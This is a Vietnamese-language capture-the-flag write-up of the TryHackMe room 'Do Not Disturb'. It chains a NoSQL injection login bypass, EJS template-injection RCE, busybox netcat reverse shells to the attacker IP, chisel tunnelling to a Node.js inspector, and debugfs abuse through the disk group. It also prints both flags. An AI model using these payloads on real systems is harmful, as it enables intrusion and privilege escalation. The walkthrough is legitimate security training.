---
title: "Do Not Disturb"
date: 2026-12-17
draft: false
categories: ["TryHackMe"]
tags: ["boot2root", "tryhackme"]
series: ["TryHackMe"]
math: false
toc: true
description: "Đầu tiên mình recon mục tiêu với threader3000 và nmap, kết quả cho thấy có 2 dịch vụ đang chạy trên máy mục tiêu: 22/tcp (SSH) không có gì đặc biệt..."
---
## 1. Challenge Info

| Field | Details |
| :--- | :--- |
| **Name** | `Do Not Disturb` |
| **Platform** | `TryHackMe` |
| **Category** | `Boot2Root` |
| **Room URL** | `https://tryhackme.com/room/hh-donotdisturb-84a45644` |
| **OS / Stack** | `Linux` |
| **Date Solved** | `17/12/2026` |

## 2. TL;DR

> Mục tiêu của bài này là đọc được user flag và root flag.
> Vận dụng các lỗ hổng như NoSQL injection, SSTI trên EJS, lạm dụng Node inspector và group `disk` để leo thang đặc quyền.

## 3. Enumeration / Recon

Đầu tiên mình recon mục tiêu với `threader3000` và `nmap`, kết quả cho thấy có 2 dịch vụ đang chạy trên máy mục tiêu: `22/tcp` (SSH) không có gì đặc biệt và `80/tcp` (HTTP) cho biết ứng dụng web sử dụng nền tảng Node.js và Express.

```bash
Z1nQ in …/TryHackMe/Do_Not_Disturb on git:main ✘?  v3.14.10 (env)
❯ nmap -Pn -sC -sV 10.49.172.53 -p 22,80
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-19 22:15 +0700
Nmap scan report for 10.49.172.53
Host is up (0.25s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 c9:de:56:1b:bc:86:cc:e5:f1:42:85:3f:77:36:7c:6f (ECDSA)
|_  256 83:51:e5:1d:cb:00:97:ea:f9:22:2d:67:7e:40:31:02 (ED25519)
80/tcp open  http    Node.js (Express middleware)
|_http-title: Byte Lotus &mdash; Poolside
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.33 seconds
```

Mình truy cập vào dịch vụ `http` thì trang web render ra 1 form đăng nhập, không có bất kì thông tin đăng nhập nào bị lộ khi kiểm tra mã nguồn, và cũng không có tệp ẩn nào được tìm thấy.

![alt text](./assets/image-1.png)

Sử dụng `gobuster` để tìm kiếm các endpoint thì chỉ phát hiện 2 endpoint và `/staff` thì yêu cầu xác thực

```bash 
logout               (Status: 302) [Size: 23] [--> /]
staff                (Status: 403) [Size: 1547]
```

Mình thử kiểm tra `SQL Injection` nhưng không có kết quả. Kết hợp với việc ứng dụng chạy trên nền tảng Node.js/Express, mình dự đoán backend có thể đang sử dụng cơ sở dữ liệu `NoSQL`.

## 4. Exploitation

### 4.1. Bypass login via NoSQL injection

Mình thử chuyển hướng sang tấn công `NoSQL` với payload cơ bản cho `MongoDB`:

```
username[$ne]=1&password[$ne]=1
```

Giải thích nhanh về payload:

1. `$ne` (not equal) - là toán tử so sánh của `MongoDB`, có nghĩa là không bằng.
2. Thư viện parse query của Express là `qs` hiểu cú pháp ngoặc vuông là object lồng nhau. Cho nên khi nhận chuỗi `username[$ne]=1&password[$ne]=1`, nó có thể được parse thành:

```json
{
    "username": {"$ne": "1"},
    "password": {"$ne": "1"}
}
```

Nếu ứng dụng không kiểm tra kiểu dữ liệu đầu vào mà truyền trực tiếp object từ `req.body` vào truy vấn `findOne()`, MongoDB sẽ hiểu `$ne` là toán tử truy vấn (`username != "1"` và `password != "1"`). Điều kiện này đúng với hầu hết user nên truy vấn sẽ trả về bản ghi đầu tiên khớp điều kiện, cho phép đăng nhập mà không cần biết mật khẩu.

![alt text](./assets/image-2.png)

Tài khoản đăng nhập đã hợp lệ, tuy nhiên đây không phải là tài khoản nhân viên nên chúng ta không có quyền truy cập vào `/staff`.

![alt text](./assets/image-3.png)

Mình nhận thấy ở ô `username` của form đăng nhập có hiển thị sẵn tên tài khoản là `attendant` nên mình thử đăng nhập vào tài khoản này bằng cách chỉnh sửa payload thành:

```
username=attendant&password[$ne]=1
```

Bây giờ thì đã đăng nhập thành công và mình được chuyển hướng tới `/staff`.

### 4.2. Khai thác lỗ hổng SSTI trên EJS template engine

![alt text](./assets/image-4.png)

Ứng dụng tên là Cabana Desk cho phép chúng ta chỉnh sửa mẫu và ấn `preview` để render template  ra màn hình. Như ta có thể thấy biến `guest` đang mang giá trị là attendant.

Ứng dụng cũng xác nhận rằng nó đang sử dụng template engine là `EJS`, một template engine phổ biến trong hệ sinh thái Node.js/Express. 

Vì vậy mình sẽ test thử `SSTI` bằng cách thay `guest` bằng `7*7`, kết quả hiển thị là `49`, ta có thể xác nhận rằng ứng dụng này có tồn tại lỗ hổng `SSTI`. 

![alt text](./assets/image-5.png)


Việc tiếp theo là khai thác lỗ hổng này để thực thi RCE, các bạn có thể tham khảo payload tại [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/JavaScript.md)

```js
global.process.mainModule.require("child_process").execSync("id").toString()
```

Phân tích payload này:

1. `global.process` - truy cập object `process` toàn cục của Node.js từ scope của template EJS.
2. `mainModule.require("child_process")` - `mainModule` là module chính đang chạy (`app.js`), dùng `.require()` để nạp module lõi `child_process`.
3. `execSync("id")` - thực thi lệnh `id` đồng bộ, sau đó `.toString()` chuyển output dạng Buffer thành chuỗi để EJS render ra HTML.

Đặt biểu thức trên vào giữa cặp `<%= ... %>` của EJS:

```js
<%= global.process.mainModule.require("child_process").execSync("id").toString() %>
```

```bash
Dear uid=996(poolside) gid=996(poolside) groups=996(poolside)
, your Byte Lotus cabana is confirmed.
```

Output hiển thị kết quả trả về của lệnh `id`, thực hiện RCE thành công.

### 4.3. User flag

```js
global.process.mainModule.require("child_process").execSync("busybox nc 192.168.165.100 4444 -e sh").toString()
```

![alt text](./assets/image-6.png)

Mình thực hiện lấy reverse shell thành công và người dùng hiện tại đang là `poolside`, xem qua thư mục home thì còn 2 user khác là `pipelinesvc` và `ubuntu` nhưng không có quyền truy cập.

Truy cập vào `/home/poolside` và ta lấy được user flag.

![alt text](./assets/image-7.png)

```text 
THM{w4rm_s3ss10n_h1j4ck3d}
```

## 5. Privilege Escalation

Như thường lệ, mình bắt đầu chạy `sudo -l` để kiểm tra các lệnh mà user hiện tại được phép thực thi với quyền `sudo`. Tuy nhiên lệnh này yêu cầu mật khẩu của `poolside` mà mình chưa có, nên chưa thể xem được.

```bash
poolside@tryhackme-2404:~$ sudo -l
[sudo] password for poolside:
sudo: a password is required
```

Tiếp theo mình liệt kê các file có bit SUID bằng lệnh `find / -perm -4000 2>/dev/null` nhưng cũng không phát hiện binary nào bất thường có thể lợi dụng để leo quyền.

![alt text](./assets/image-8.png)

Sau khi chạy 2 lệnh trên mà không thu được gì hữu ích, mình kiểm tra các tiến trình đang chạy bằng `ps auxww` và để ý thấy có một tiến trình Node.js khác đang chạy dưới quyền `pipelinesvc`:

![alt text](./assets/image-9.png)


```bash
pipelin+     599  0.0  2.2 856472 45072 ?        Ssl  15:12   0:00 /usr/bin/node --inspect=127.0.0.1:9229 processor.js
poolside     601  1.2  4.4 1043876 88304 ?       Ssl  15:12   0:11 /usr/bin/node app.js
```

Sau khi tham khảo [bài viết này](https://nodejs.org/learn/getting-started/debugging), mình biết được `--inspect` là cờ bật chế độ gỡ lỗi (Node.js Inspector), cho phép thực thi mã tùy ý nếu truy cập được vào phiên debug.

![alt text](./assets/image-10.png)

Do cổng debug này chỉ lắng nghe trên giao diện `loopback` (`127.0.0.1`) của máy mục tiêu nên từ máy attacker không thể kết nối trực tiếp được. Để giải quyết vấn đề này, mình sử dụng `chisel` — một công cụ hỗ trợ `tunneling / reverse port forwarding` qua HTTP — để chuyển tiếp port `9229` từ máy mục tiêu về máy attacker.

### 5.1. Reverse port forwarding

Do máy mục tiêu chưa có sẵn `chisel`, mình mở HTTP server trên máy attacker để máy mục tiêu tải binary này về qua `curl`. 

```bash 
Z1nQ in ~/TryHackMe
❯ ll
total 12M
-rw-r--r-- 1 quang quang 6.0K Nov  7 15:27 ap-south-1-0xZinQ-regular.ovpn
-rwxr-xr-x 1 quang quang  12M Nov 29 00:37 chisel

Z1nQ in ~/TryHackMe
❯ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

![alt text](./assets/image-11.png)

Sau khi tải xong thì cấp quyền thực thi cho file này: `chmod +x /tmp/chisel`

- Máy `attacker` ta chạy lệnh sau: `chisel server --reverse --port 8081`

- Máy mục tiêu: `/tmp/chisel client <ip-attacker>:8081 R:9229:127.0.0.1:9229`

### 5.2. Kết nối tới cổng debug

Sau khi tạo tunnel thành công, trên trình duyệt của máy attacker, mình truy cập `chrome://inspect` -> **Configure...** -> nhập `127.0.0.1:9229`. Khi thấy **Remote Target** hiển thị tiến trình `processor.js`, mình nhấn **inspect** để mở DevTools rồi chuyển sang tab **Console**.

![alt text](./assets/image-12.png)

Vì mã JavaScript chạy trong Console này được thực thi trực tiếp trong runtime của tiến trình `processor.js`, mình thử nạp `child_process` để kiểm tra user hiện tại:

```js
process.mainModule.require("child_process").execSync("id").toString()
```

Kết quả:

![alt text](./assets/image-13.png)

Để có shell cho dễ làm việc, mình bật `penelope -p 4445` rồi gửi tiếp lệnh cho inspector để nó gọi ngược shell về máy attacker:

```js
process.mainModule.require("child_process").exec("busybox nc 192.168.165.100 4445 -e sh")
```

Lúc này mình đã có shell `pipelinesvc`. Kiểm tra `id` thì thấy user này thuộc group `disk`:

```bash
id
uid=995(pipelinesvc) gid=995(pipelinesvc) groups=995(pipelinesvc),6(disk)

lsblk1
NAME        MAJ:MIN RM   SIZE RO TYPE MOUNTPOINTS
nvme0n1     259:0    0    20G  0 disk
└─nvme0n1p1 259:2    0    20G  0 part /
```

Group `disk` cho phép đọc trực tiếp block device `/dev/nvme0n1p1` (quyền `brw-rw---- root disk`), nên mình dùng `debugfs` để đọc file của root mà không cần leo lên root:

```bash
debugfs -R "cat /root/root.txt" /dev/nvme0n1p1
```

```bash
THM{r4w_d1sk_4cc3ss_w4s_t00_much}
```

Lưu ý ban đầu mình thử `/dev/nvme0n1` thì báo `Bad magic number in super-block` vì đó là cả ổ đĩa chứa partition table, phải trỏ vào `/dev/nvme0n1p1` mới đúng filesystem.

## 6. Flags & Takeaways

- **User Flag:** `THM{w4rm_s3ss10n_h1j4ck3d}`
- **Root Flag:** `THM{r4w_d1sk_4cc3ss_w4s_t00_much}`
- **Bài học rút ra:**
  - Không đưa input người dùng vào truy vấn NoSQL dưới dạng object; phải validate kiểu dữ liệu và không để `qs` parse các key lạ như `$ne`.
  - Không render template EJS từ input người dùng (SSTI) - chỉ dùng template tĩnh hoặc escape/validate dữ liệu trước khi render.
  - Không bật Node.js Inspector (`--inspect`) trên môi trường production; vì ngay cả khi bind `127.0.0.1`, bất kỳ user local nào trên cùng máy chủ vẫn có thể kết nối hoặc port-forward ra ngoài nếu không được cách ly quyền truy cập.
  - Nguyên tắc least privilege: không đưa user dịch vụ vào group `disk` vì chỉ cần đọc block device là có thể đọc được file của root như `/root/root.txt` bằng `debugfs`.
